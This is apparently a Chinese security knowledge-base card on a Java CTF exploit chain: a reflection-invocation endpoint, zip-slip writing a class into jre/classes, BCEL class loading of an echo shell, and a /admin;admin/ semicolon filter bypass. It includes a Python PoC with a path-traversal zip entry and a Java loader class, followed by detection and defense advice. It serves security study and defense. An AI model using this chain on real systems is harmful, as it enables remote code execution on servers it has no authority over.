---
id: web-java-rce-reflect-invoke-endpoint-zipslip-jre-classes-bcel
title: 参数化反射调用接口 + zip-slip 写 class 到 jre/classes + BCEL 加载：GetClassValue 任意方法调用链 RCE
type: scenario
domain: web
path: web/java/rce
technique: reflect-method-invoke-endpoint-zipslip-jre-classes-bcel-loader-rce
tags:
- java
- rce
- reflection
- zip-slip
- bcel
- classloader
- jre-classes
- semicolon-bypass
- ctf
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1042
  verified_at: '2026-12-10T12:37:42+08:00'
  notes: 对照原文与ezUtil相关图片28-35核对：GetClassValue 的 clazzName/methodName/fieldName 反射调用与 serialize/readObject 黑名单（图28/29）、generateZip 与 unZipFile 的 ./+条目名 zip-slip（图30/31）、FilterConfig 双过滤器顺序（图32）、handleFilter 取 admin/ 后片段查 ../;（图33）、AdminFilter 对 /admin/ 前缀 403（图34）、/admin;admin/api 绕过与 CMD 头回显 flag（图35）均与卡片一致。卡片与 staging 草稿一致；7 个 skipped 的既有卡逐一确认存在且同源（fastjson/BAD-JSONArray、BasicDataSource+BCEL、SnakeYaml C3P0、Shiro heapdump/AES-GCM/瘦身、aspectj StoreableCachingMap+UserBean.readObject），跳过成立。CTF 题解无版本信息，未设 affected_versions。
url: /docs/web/java/rce/web-java-rce-reflect-invoke-endpoint-zipslip-jre-classes-bcel/
draft: false
kb_aliases:
- 任意类方法调用接口
- clazzName/methodName/fieldName 反射调用
- GetClassValue 利用链
- generateZip/unZipFile zip-slip
- 写 jre/classes 引导类路径
- /admin;admin/ 分号绕过
- BCEL ClassLoader 回显马
---

## 一句话结论

当 Java Web 应用暴露"用户提交 `clazzName`/`methodName`/`fieldName` 数组、服务端按名反射调用"的参数化反射接口时，它就等于一个任意类方法调用原语：借应用自带的 `FileUtil.generateZip`/`unZipFile`（zip 条目名不过滤）做 zip-slip，把恶意 class 写到 JDK 8 的 `JAVA_HOME/jre/classes`（引导类路径目录），再通过同一接口调用刚写入的类加载 `$$BCEL$$` 编码的回显马完成 RCE；若目标还有"定位 `admin/` 后检查后缀是否含 `../`/`;` 的 handleFilter"与"对原始 URI 以 `/admin/` 开头直接 403 的 AdminFilter"，用 `/admin;admin/api/...` 的分号路径参数即可让两侧校验同时失效而路由仍落到后台接口。

## 原理

- **参数化反射调用 = 任意方法调用原语**：接口接收 `data: {clazzName, methodName, fieldName[]}`，服务端用反射按类名/方法名/参数数组调用目标方法。类名与方法名完全由请求决定，攻击者可以把应用 classpath 上任何有用的类和方法当"工具函数"调用，参数强转/装箱由反射完成。本例还内置了一个微黑名单（methodName 含 `serialize`/`readObject` 即拒绝），但本链只用 `generateZip`/`unZipFile`/`BCELloader`，完全不受影响——黑名单式防御在"任意方法调用"面前基本无效。
- **应用自带 zip 工具放大危害**：`FileUtil.generateZip(zipBase64, folderPath, fileName)` 对上传内容不做过滤，可写入任意 zip；`FileUtil.unZipFile(zipFile)` 解压时对条目名不做过滤，直接把 `./` 与条目名拼接（`new File("./" + entryName)`），条目名可写成 `../../../../../../../../usr/lib/jvm/java-8-openjdk-amd64/jre/classes/BCELClassLoader.class`，实现任意路径写入。
- **为什么写到 `jre/classes` 就能被加载**：JDK 8 的 `JAVA_HOME/jre/classes` 位于引导类路径（bootclasspath 目录）上，写入其中的 class 可被系统类加载器按类名直接找到；因此把 `BCELClassLoader.class` 写进去后，用同一反射接口调用 `BCELClassLoader.BCELloader("$$BCEL$$...")` 即可执行该类的静态方法。
- **BCEL 收尾**：`com.sun.org.apache.bcel.internal.util.ClassLoader.loadClass("$$BCEL$$...")` 会在内部把编码串还原成字节码并 `defineClass`，最终的回显马在静态块里从当前请求上下文取响应流执行命令——不需要再落第二个文件。
- **分号路径参数绕过双过滤器**：`handleFilter` 在原始 URL 中定位第一个 `admin/` 子串，取其后到下一个 `/` 的片段并 URL 解码，若含 `../` 或 `;` 则 403；`AdminFilter` 则对 `getRequestURI()` 以 `/admin/` 开头的请求直接返回 403（即它负责拦截所有后台路径）。请求 `/admin;admin/api/GetClassValue` 时：第一个 `admin/` 出现在第二段（其后 `api/GetClassValue`，不含 `../`/`;`），handleFilter 放行；原始 URI 以 `/admin;` 开头、不满足 `/admin/` 前缀，AdminFilter 也不拦；同时 Tomcat 把 `;admin` 当作路径参数剥离，请求最终仍映射到 `/admin/api/GetClassValue`。本质是过滤器看的是未经规范化的原始 URI，而路由用的是剥离路径参数后的 servlet 路径。
- **为什么成立**：整条链只依赖"任意方法调用 + 任意文件写 + 可写引导类路径"三个条件，全部来自应用自身功能与 JDK 8 目录布局，不需要反序列化、不需要出网，也不依赖第三方 gadget。

## 触发条件

- 存在参数化反射调用接口（类名/方法名/参数均由用户可控），且未做类/方法白名单。
- 应用 classpath 内存在可被滥用的"写文件/解压"工具方法，且其参数可由反射接口完整传入（如 `generateZip`、`unZipFile`）。
- 目标为 JDK 8（存在 `jre/classes` 引导目录）且进程用户对 `JAVA_HOME/jre/classes` 有写权限（容器内 root 运行的应用常见）。
- 前置过滤器采用子串/前缀判断且未做路径规范化；`com.sun.org.apache.bcel` 内部包可用（标准 JDK 自带）。
- 仅限授权测试与 CTF 环境。

## 利用步骤

1. 探测反射调用接口的参数结构：确认 `clazzName`/`methodName`/`fieldName` 的字段名与类型转换方式（可先用无副作用方法验证调用成功）。
2. 构造 zip：把一个 `BCELClassLoader` 类（内含调用 BCEL ClassLoader 的静态方法）压缩，条目名设为 `../../../../../../../../usr/lib/jvm/java-8-openjdk-amd64/jre/classes/BCELClassLoader.class`。
3. 反射调用 `FileUtil.generateZip(<zip base64>, ".", "output")` 把 zip 写入工作目录。
4. 反射调用 `FileUtil.unZipFile("output.zip")` 触发 zip-slip，把 class 写进 `jre/classes`。
5. 反射调用 `BCELClassLoader.BCELloader("$$BCEL$$...")`，加载编码好的回显马（静态块中从请求头取命令并写回响应）。
6. 若后台路由被过滤器拦截，改用 `/admin;admin/api/GetClassValue` 形式：`;admin` 作为路径参数被 Tomcat 剥离用于路由，原始 URI 又同时躲过两段过滤器校验。
7. 携带命令请求头（如 `CMD: cat flag`）请求接口，读取回显。

## PoC

```python
import base64, zipfile, requests

def b64(path):
    return base64.b64encode(open(path, "rb").read()).decode()

url = "http://target:8090"

# 1) 恶意 zip：条目名穿越到 jre/classes
arcname = "../../../../../../../../usr/lib/jvm/java-8-openjdk-amd64/jre/classes/BCELClassLoader.class"
with zipfile.ZipFile("output.zip", "w", zipfile.ZIP_DEFLATED) as z:
    z.write("BCELClassLoader.class", arcname)

# 2) 反射调用 generateZip 落 zip
requests.post(url + "/admin;admin/api/GetClassValue", json={"data": {
    "clazzName": "com.polar.ctf.admin.util.FileUtil",
    "methodName": "generateZip",
    "fieldName": [b64("output.zip"), ".", "output"]}})

# 3) 反射调用 unZipFile 触发 zip-slip
requests.post(url + "/admin;admin/api/GetClassValue", json={"data": {
    "clazzName": "com.polar.ctf.admin.util.FileUtil",
    "methodName": "unZipFile",
    "fieldName": ["output.zip"]}})

# 4) 调用刚写入 jre/classes 的类，加载 BCEL 回显马
requests.post(url + "/admin;admin/api/GetClassValue",
              json={"data": {"clazzName": "BCELClassLoader",
                             "methodName": "BCELloader",
                             "fieldName": ["$$BCEL$$...."]}},
              headers={"CMD": "cat flag"})
```

```java
// BCELClassLoader：写入 jre/classes 的跳板类
public class BCELClassLoader {
    public static Boolean BCELloader(String BCEL) throws Exception {
        ClassLoader cl = (ClassLoader) Class
                .forName("com.sun.org.apache.bcel.internal.util.ClassLoader")
                .getDeclaredConstructor().newInstance();
        Class<?> c = (Class<?>) cl.getClass().getMethod("loadClass", String.class)
                .invoke(cl, BCEL);
        c.newInstance();
        return true;
    }
}
```

## 变体与关联

- **入口变体**：任何"按用户输入反射调用类/方法"的功能都可替换本链入口（任务调度 invokeTarget、表达式/模板反射、Bean 调用工具等）；纯反射写文件之外，也可调用其它危险静态方法（执行命令、加载库）直接收尾。
- **写入位置变体**：`jre/classes` 之外，`jre/lib/ext` 下写 jar、应用 classpath 目录、`lib/` 等可写类路径位置都能让"写文件原语"升级为类加载执行。
- **过滤器变体**：分号路径参数（`;`）之外，`..;`、双重编码、`/admin/..;/`、大小写与前缀差异等都是"过滤器路径表示与路由路径表示不一致"的同类问题。
- 关联：[[web-java-classloader-bcel-utility-encode-loadclass-primitive]]（BCEL ClassLoader 编码与加载原语）、[[web-generic-file-upload-zip-slip-webshell-write]]（zip-slip 任意写）、[[web-java-deser-fury-priorityqueue-aspectj-jre-jar-write-rce]]（写 JRE 类路径后加载执行）、[[web-java-component-tomcat-semicolon-path-param-access-bypass]] 与 [[web-generic-auth-newbeemall-semicolon-admin-bypass]]（分号路径参数鉴权绕过）、[[web-java-rce-ruoyi-job-invoke-target-reflection-snakeyaml]]（另一类反射调用入口）。
- 边界：JDK 9+ 无 `jre/classes` 目录，需换其它可写类路径位置；反射接口若做了类/方法白名单或参数强校验则失效；运行用户对 JAVA_HOME 只读时写入失败。

## 检测与防御

- 检测：接口参数中出现 `clazzName`/`methodName` 且指向系统类或工具类；应用进程写 `JAVA_HOME/jre/classes`、`jre/lib/ext` 等敏感目录；请求 URI 含 `;` 且与过滤器白名单路径存在差异；短时间内同一接口连续调用不同类方法形成"上传-解压-加载"序列。
- 防御：反射调用接口必须使用服务端固定枚举的类/方法白名单，禁止由请求指定类名方法名；zip 解压对条目名做规范化并校验目标路径必须位于解压目录内；过滤器基于规范化后的 servlet path 判断，并对 `;` 路径参数做统一处理；JVM 不以 root 运行、JAVA_HOME 只读挂载；升级 JDK 并监控类路径目录写入。
